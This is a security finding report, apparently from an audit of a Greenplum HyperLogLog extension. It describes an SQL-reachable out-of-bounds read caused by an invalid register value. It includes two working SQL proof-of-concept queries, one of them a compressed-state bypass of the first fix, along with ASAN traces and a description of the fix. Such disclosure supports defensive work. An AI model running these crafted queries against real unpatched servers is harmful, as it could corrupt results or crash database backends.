# Unpacked HLL register causes an out-of-bounds read

## Finding

`gp_hyperloglog_estimator` accepts a textual state whose header and length are valid but whose unpacked register byte does not fit the declared register width. With `binbits = 4`, a register byte of `255` is read as signed `char` value `-1`. `gp_hll_estimate_dense()` then indexes `PE[-1]` at `src/backend/utils/hyperloglog/gp_hyperloglog.c:362`.

The type input function and `gp_hyperloglog_get_estimate()` are built-in SQL-callable functions. Their `pg_proc` entries have no explicit ACL, so the built-in default permits `PUBLIC` execution.

## SQL reproducer

This constructs the type's base64 text input from the same raw bytes used by the regression test:

```sql
WITH state_bytes AS (
  SELECT set_byte(set_byte(set_byte(set_byte(
           decode(repeat('00', 168), 'hex'), 0, 4), 1, 4), 2, 2), 3, 2) AS bytes
), bad_state AS (
  SELECT replace(encode(set_byte(bytes, 72, 255), 'base64'), E'\n', '') AS state
  FROM state_bytes
)
SELECT gp_hyperloglog_get_estimate(state::gp_hyperloglog_estimator)
FROM bad_state;
```

Body offsets 0-3 encode `b=4`, `binbits=4`, structure version 2, and `UNPACKED`; body offset 72 is the first register byte. The state passes the prior length and header checks.

## Runtime evidence

Against the unpatched ASAN build, the query aborts with:

```text
ERROR: AddressSanitizer: global-buffer-overflow
READ of size 8
#0 gp_hll_estimate_dense ... gp_hyperloglog.c:362
#1 gp_hll_estimate ... gp_hyperloglog.c:338
#2 gp_hyperloglog_estimate ... gp_hyperloglog.c:829
#3 gp_hyperloglog_get_estimate ... gp_hyperloglog.c:1294
```

ASAN locates the read 8 bytes before the 512-byte `PE` global, confirming `PE[-1]`. An uninstrumented release build returned the nonsensical estimate `1.032617172666144`; no release SIGSEGV was observed. Classification: SQL-reachable out-of-bounds read and ASAN-detected backend abort, without a demonstrated release-build crash.

## Compressed-state bypass

The first fix validated unpacked input states, but the same invalid register
could bypass that check inside a compressed state. This SQL builds a valid
PGLZ literal stream that expands to sixteen `0xff` registers while declaring
four-bit registers:

```sql
WITH state_bytes AS (
  SELECT decode(repeat('00', 72) ||
                '00ffffffffffffffff00ffffffffffffffff' || repeat('00', 4),
                'hex') AS bytes
), bad_state AS (
  SELECT replace(encode(set_byte(set_byte(set_byte(set_byte(
           bytes, 0, 252), 1, 4), 2, 2), 3, 0), 'base64'), E'\n', '') AS state
  FROM state_bytes
)
SELECT gp_hyperloglog_get_estimate(state::gp_hyperloglog_estimator)
FROM bad_state;
```

On the current pre-change build this returned `Infinity`; `gp_hll_unpack()`
expanded the counter and `gp_hll_estimate_dense()` indexed `PE[-1]`. A follow-up
`SELECT 42` succeeded. This is the same invalid-register root cause as the
original finding, so it is recorded as a bypass of that fix rather than a
separate finding. The fix now rejects incomplete PGLZ output and revalidates
the unpacked state before estimate code can consume it. The regression case
expects `invalid gp_hyperloglog register value 255 for register width 4`.

The patched regression suite has not been run in this worktree; it is
unconfigured. The ASAN evidence above is from the original unpatched build.
